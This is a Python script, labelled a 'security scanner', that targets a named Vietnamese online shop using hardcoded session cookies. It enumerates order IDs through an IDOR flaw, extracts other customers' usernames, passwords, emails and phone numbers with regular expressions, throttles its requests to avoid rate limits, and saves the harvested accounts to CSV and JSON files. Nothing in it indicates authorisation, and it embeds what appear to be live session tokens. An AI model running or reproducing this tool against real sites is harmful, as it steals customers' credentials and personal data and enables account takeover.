import requests
import re
import json
from urllib.parse import urljoin, unquote
from bs4 import BeautifulSoup
import time
from datetime import datetime
import csv
import random

class ImprovedSecurityScanner:
    def __init__(self, base_url, cookies=None):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        self.vulnerabilities = []
        self.leaked_accounts = []
        self.tested_ids = set()
        self.success_count = 0
        
        # Decode cookies nếu bị URL encode
        if cookies:
            decoded_cookies = {}
            for key, value in cookies.items():
                decoded_cookies[key] = unquote(value)
            self.session.cookies.update(decoded_cookies)
        
        # Realistic headers
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
        })
    
    def verify_authentication(self):
        """Kiểm tra xem đã đăng nhập chưa"""
        print("\n" + "="*70)
        print("VERIFY AUTHENTICATION")
        print("="*70)
        
        test_endpoints = [
            '/account/profile',
            '/account',
            '/tai-khoan',
        ]
        
        for endpoint in test_endpoints:
            try:
                url = f"{self.base_url}{endpoint}"
                response = self.session.get(url, timeout=10, allow_redirects=True)
                
                # Check redirect về login
                if 'login' in response.url.lower() or 'dang-nhap' in response.url.lower():
                    print(f"❌ BỊ REDIRECT VỀ LOGIN")
                    print(f"   Endpoint: {endpoint}")
                    return False
                
                # Check logged in indicators
                logged_in_keywords = [
                    'đăng xuất', 'logout', 'log out',
                    'tài khoản của', 'my account',
                    'số dư', 'balance'
                ]
                
                if any(kw in response.text.lower() for kw in logged_in_keywords):
                    print(f"✅ ĐÃ XÁC THỰC THÀNH CÔNG")
                    print(f"   Endpoint: {endpoint}")
                    print(f"   Status: {response.status_code}")
                    return True
                    
            except Exception as e:
                print(f"⚠️  Lỗi test {endpoint}: {e}")
                continue
        
        print(f"❌ KHÔNG THỂ XÁC THỰC")
        return False
    
    def smart_find_order_ids(self, orders_url=None):
        """Tìm order IDs thông minh từ orders page"""
        print("\n" + "="*70)
        print("SMART ORDER ID DISCOVERY")
        print("="*70)
        
        # Thử nhiều endpoints
        if orders_url:
            endpoints = [orders_url]
        else:
            endpoints = [
                '/account/orders',
                '/orders',
                '/tai-khoan/don-hang',
                '/account/purchases',
            ]
        
        found_ids = set()
        
        for endpoint in endpoints:
            try:
                url = f"{self.base_url}{endpoint}"
                print(f"\n🔍 Checking: {endpoint}")
                
                response = self.session.get(url, timeout=10, allow_redirects=True)
                
                if response.status_code != 200:
                    print(f"   Status: {response.status_code} - Skip")
                    continue
                
                if 'login' in response.url.lower():
                    print(f"   Redirect to login - Skip")
                    continue
                
                print(f"   Status: {response.status_code} ✓")
                
                # Extract order IDs với nhiều patterns
                patterns = [
                    r'/account/orders/(?:accounts|accounts-v2|detail)/(\d+)',
                    r'order[_-]?id["\s:=]+["\']?(\d+)',
                    r'data-order[_-]?id["\s:=]+["\']?(\d+)',
                    r'/orders?/(\d+)',
                    r'#(\d{6,})',  # Order IDs thường dài
                    r'đơn\s*hàng["\s:#]+(\d+)',
                ]
                
                for pattern in patterns:
                    matches = re.findall(pattern, response.text, re.IGNORECASE)
                    found_ids.update(matches)
                
                # Tìm trong JavaScript
                js_pattern = r'(?:orderId|order_id|orderNumber)["\s:=]+(\d+)'
                js_matches = re.findall(js_pattern, response.text, re.IGNORECASE)
                found_ids.update(js_matches)
                
                if found_ids:
                    print(f"   ✅ Found {len(found_ids)} order IDs")
                    break
                else:
                    print(f"   ⚠️  No order IDs found")
                    
            except Exception as e:
                print(f"   ❌ Error: {e}")
                continue
        
        # Convert to sorted list
        order_ids = sorted([int(id) for id in found_ids if id.isdigit()])
        
        if order_ids:
            print(f"\n✅ TOTAL DISCOVERED: {len(order_ids)} order IDs")
            print(f"   Range: {min(order_ids)} - {max(order_ids)}")
            print(f"   Sample: {order_ids[:10]}")
        else:
            print(f"\n⚠️  NO ORDER IDs FOUND")
        
        return order_ids
    
    def extract_credentials(self, html, order_id):
        """Extract credentials với improved patterns"""
        soup = BeautifulSoup(html, 'html.parser')
        text = soup.get_text()
        
        credentials = {
            'order_id': order_id,
            'username': None,
            'password': None,
            'email': None,
            'phone': None,
            'additional_info': []
        }
        
        # Improved patterns
        patterns = {
            'username': [
                r'(?:tài khoản|username|user|tk|acc|account)[\s:：=]+([^\s\n\r<>|]+)',
                r'<strong>.*?(?:tài khoản|username).*?</strong>[\s:：]*([^\s\n\r<>|]+)',
                r'User(?:name)?[\s:：]+([^\s\n\r<>|]+)',
            ],
            'password': [
                r'(?:mật khẩu|password|pass|mk|pwd)[\s:：=]+([^\s\n\r<>|]+)',
                r'<strong>.*?(?:mật khẩu|password).*?</strong>[\s:：]*([^\s\n\r<>|]+)',
                r'Pass(?:word)?[\s:：]+([^\s\n\r<>|]+)',
            ],
            'email': [
                r'([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})',
            ],
            'phone': [
                r'(?:phone|điện thoại|sdt)[\s:：]+([0-9]{10,11})',
                r'\b(0[0-9]{9,10})\b',
                r'(\+84[0-9]{9,10})',
            ],
        }
        
        # Extract
        for field, pattern_list in patterns.items():
            for pattern in pattern_list:
                match = re.search(pattern, text, re.IGNORECASE)
                if match:
                    value = match.group(1).strip()
                    # Validate
                    if value and len(value) > 2 and len(value) < 100:
                        credentials[field] = value
                        break
        
        # Extract additional info (server, rank, etc.)
        additional_patterns = [
            (r'(?:server|máy chủ)[\s:：]+([^\n\r]+)', 'server'),
            (r'(?:rank|cấp bậc)[\s:：]+([^\n\r]+)', 'rank'),
            (r'(?:level|lv)[\s:：]+(\d+)', 'level'),
            (r'(?:gems?|kim cương)[\s:：]+([\d,]+)', 'gems'),
        ]
        
        for pattern, field_name in additional_patterns:
            match = re.search(pattern, text, re.IGNORECASE)
            if match:
                credentials['additional_info'].append({
                    field_name: match.group(1).strip()
                })
        
        return credentials
    
    def test_idor_smart(self, endpoint_patterns, discovered_ids=None, max_test=100):
        """Smart IDOR testing"""
        print("\n" + "="*70)
        print("IDOR VULNERABILITY TEST - SMART MODE")
        print("="*70)
        
        # Nếu có discovered IDs, test xung quanh chúng
        if discovered_ids:
            test_ids = self.generate_smart_test_ids(discovered_ids, max_test)
        else:
            test_ids = range(1, max_test + 1)
        
        print(f"\n📊 Test plan:")
        print(f"   Total IDs to test: {len(test_ids)}")
        print(f"   Endpoints: {len(endpoint_patterns)}")
        
        vulnerable_endpoints = []
        total_leaked = 0
        
        for pattern in endpoint_patterns:
            print(f"\n{'─'*70}")
            print(f"Testing: {pattern}")
            print(f"{'─'*70}")
            
            accessible_count = 0
            leaked_count = 0
            consecutive_404 = 0
            
            for test_id in test_ids:
                # Skip nếu đã test
                if test_id in self.tested_ids:
                    continue
                
                url = f"{self.base_url}{pattern.replace('{id}', str(test_id))}"
                
                try:
                    response = self.session.get(url, timeout=10, allow_redirects=False)
                    self.tested_ids.add(test_id)
                    
                    if response.status_code == 200:
                        consecutive_404 = 0
                        accessible_count += 1
                        
                        # Check sensitive content
                        sensitive_keywords = [
                            'password', 'mật khẩu', 'username', 
                            'tài khoản', 'account', 'email'
                        ]
                        
                        has_sensitive = any(
                            kw in response.text.lower() 
                            for kw in sensitive_keywords
                        )
                        
                        if has_sensitive:
                            # Extract credentials
                            creds = self.extract_credentials(response.text, test_id)
                            
                            if creds['username'] or creds['password']:
                                leaked_count += 1
                                total_leaked += 1
                                self.leaked_accounts.append(creds)
                                
                                print(f"\n  🚨 LEAKED #{test_id}:")
                                print(f"     User: {creds['username'] or 'N/A'}")
                                print(f"     Pass: {creds['password'] or 'N/A'}")
                                print(f"     Email: {creds['email'] or 'N/A'}")
                                
                                # Save HTML
                                if leaked_count <= 5:
                                    filename = f"leaked_{test_id}.html"
                                    with open(filename, 'w', encoding='utf-8') as f:
                                        f.write(response.text)
                                    print(f"     💾 Saved: {filename}")
                        
                        # Progress
                        if accessible_count % 5 == 0:
                            print(f"  📈 Progress: {accessible_count} accessible, {leaked_count} leaked")
                    
                    elif response.status_code == 404:
                        consecutive_404 += 1
                        # Stop nếu liên tục 10 404s
                        if consecutive_404 >= 10:
                            print(f"  ⏹️  Stopping: 10 consecutive 404s")
                            break
                    
                    elif response.status_code == 403:
                        print(f"  🚫 403 Forbidden at ID {test_id}")
                    
                    # Random delay để tránh rate limit
                    time.sleep(random.uniform(0.3, 0.8))
                    
                except requests.exceptions.Timeout:
                    print(f"  ⏱️  Timeout at ID {test_id}")
                except Exception as e:
                    print(f"  ⚠️  Error at ID {test_id}: {type(e).__name__}")
            
            # Summary cho endpoint này
            print(f"\n  {'─'*60}")
            print(f"  Endpoint: {pattern}")
            print(f"  Accessible: {accessible_count}")
            print(f"  Leaked: {leaked_count}")
            print(f"  {'─'*60}")
            
            if leaked_count > 0:
                vulnerable_endpoints.append({
                    'endpoint': pattern,
                    'accessible': accessible_count,
                    'leaked': leaked_count
                })
        
        # Log vulnerability
        if total_leaked > 0:
            self.vulnerabilities.append({
                'severity': 'CRITICAL',
                'type': 'IDOR with Credential Leakage',
                'description': f'Found {total_leaked} leaked accounts across {len(vulnerable_endpoints)} endpoints',
                'endpoints': vulnerable_endpoints,
                'timestamp': datetime.now().isoformat()
            })
        
        print(f"\n{'='*70}")
        print(f"IDOR TEST SUMMARY:")
        print(f"  Total leaked accounts: {total_leaked}")
        print(f"  Vulnerable endpoints: {len(vulnerable_endpoints)}")
        print(f"{'='*70}")
        
        return total_leaked
    
    def generate_smart_test_ids(self, discovered_ids, max_test):
        """Generate IDs xung quanh discovered IDs"""
        if not discovered_ids:
            return list(range(1, max_test + 1))
        
        test_ids = set(discovered_ids)
        
        # Add IDs xung quanh mỗi discovered ID
        for order_id in discovered_ids:
            # Before
            for i in range(1, 11):
                test_ids.add(order_id - i)
            # After
            for i in range(1, 11):
                test_ids.add(order_id + i)
        
        # Add random IDs
        min_id = min(discovered_ids)
        max_id = max(discovered_ids)
        for _ in range(20):
            test_ids.add(random.randint(min_id, max_id))
        
        # Filter valid IDs
        valid_ids = [id for id in test_ids if id > 0]
        
        # Limit
        if len(valid_ids) > max_test:
            valid_ids = random.sample(valid_ids, max_test)
        
        return sorted(valid_ids)
    
    def save_results(self):
        """Lưu kết quả"""
        print("\n" + "="*70)
        print("SAVING RESULTS")
        print("="*70)
        
        # Save vulnerabilities
        if self.vulnerabilities:
            with open('vulnerabilities.json', 'w', encoding='utf-8') as f:
                json.dump(self.vulnerabilities, f, indent=2, ensure_ascii=False)
            print("✅ vulnerabilities.json")
        
        # Save leaked accounts
        if self.leaked_accounts:
            # CSV
            with open('leaked_accounts.csv', 'w', newline='', encoding='utf-8') as f:
                fieldnames = ['order_id', 'username', 'password', 'email', 'phone']
                writer = csv.DictWriter(f, fieldnames=fieldnames)
                writer.writeheader()
                for acc in self.leaked_accounts:
                    writer.writerow({k: acc.get(k, 'N/A') for k in fieldnames})
            
            print("✅ leaked_accounts.csv")
            
            # JSON
            with open('leaked_accounts.json', 'w', encoding='utf-8') as f:
                json.dump(self.leaked_accounts, f, indent=2, ensure_ascii=False)
            print("✅ leaked_accounts.json")
            
            print(f"\n📊 Total leaked: {len(self.leaked_accounts)} accounts")
    
    def run_scan(self, orders_url=None, max_test=100):
        """Main scan"""
        print("\n" + "="*70)
        print("IMPROVED SECURITY SCANNER v3")
        print(f"Target: {self.base_url}")
        print(f"Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("="*70)
        
        # Step 1: Verify auth
        if not self.verify_authentication():
            print("\n❌ Không thể xác thực. Cần cookies hợp lệ!")
            return
        
        # Step 2: Discover order IDs
        discovered_ids = self.smart_find_order_ids(orders_url)
        
        # Step 3: Test IDOR
        endpoints = [
            '/account/orders/accounts/{id}',
            '/account/orders/accounts-v2/{id}',
            '/account/orders/{id}',
            '/orders/{id}',
        ]
        
        leaked_count = self.test_idor_smart(endpoints, discovered_ids, max_test)
        
        # Step 4: Save results
        self.save_results()
        
        # Final report
        print("\n" + "="*70)
        print("🏁 SCAN COMPLETED")
        print("="*70)
        print(f"Vulnerabilities: {len(self.vulnerabilities)}")
        print(f"Leaked accounts: {len(self.leaked_accounts)}")
        
        if leaked_count > 0:
            print("\n⚠️  CRITICAL: Website có lỗ hổng IDOR nghiêm trọng!")
            print("   → Accounts của users bị lộ credentials")
            print("   → CẦN FIX NGAY!")


# ==================== USAGE ====================
if __name__ == "__main__":
    print("""
╔══════════════════════════════════════════════════════════════╗
║         IMPROVED SECURITY SCANNER v3                         ║
║         Smart IDOR Detection + Credential Extraction         ║
╚══════════════════════════════════════════════════════════════╝
    """)
    
    # Config
    TARGET = "https://shopty.vn"
    
    COOKIES = {
        'laravel_session': 'eyJpdiI6ImNYNENOd0tST202NWhkc3gvZW9FVlE9PSIsInZhbHVlIjoiZk5hMTZGSmxZYmlVVkRUc3FZMzJYdTVZbmEzS1ZnZERRTEJwOWtoc0QzL1NwWXQ3TU04d25Ia0xtTUxwZlZzaWdUeDBsaldqWkcwVmg1K0d2Mnd1VE1oaVozV2Z6VnFHUHoyUCtBV29rdlc3YXI5dThONDFheW9WOG5xRU1XcWoiLCJtYWMiOiI4NThmNjViYzk3M2NiYTAzZmIwMjlhZDEyMGFiNTBkZmIxOGU4ODA4YmYxYjNkZGYyN2U1NmM4YmFlNjE0NjE3IiwidGFnIjoiIn0%3D',
        'XSRF-TOKEN': 'eyJpdiI6ImIxUzNYYW9jam52ZUFpcDZKcDJZTXc9PSIsInZhbHVlIjoiQ2VOcVpiRjN1R0lTMVZDMHFWTnR3QnFWc0dzMHJ4dGtkVG51dWoraXNEbWNLNkd3dENmbWdUT2tkQjl4SXQzQnU5V1RKK296QWF3QXVkKzUyU0dENm50TnNVMFJFNTJGRGR6TEkxVC9sOElDZWtvZWxnajVxNXJaSFM1SCswazMiLCJtYWMiOiI5M2I0M2M3YTJlMzYzYmZkNGEzMGYzYzAwODZhNTQ0ZWFlMWEwYTA5NjJlNTZmYWEwYjE4NjA3MjlhN2Y5NjM5IiwidGFnIjoiIn0%3D',
    }
    
    # Tạo scanner
    scanner = ImprovedSecurityScanner(
        base_url=TARGET,
        cookies=COOKIES
    )
    
    # Run scan
    scanner.run_scan(
        orders_url=None,  # Hoặc '/account/orders' nếu biết
        max_test=100      # Số IDs tối đa test
    )
    
    print("\n" + "="*70)
    print("✅ DONE!")
    print("="*70)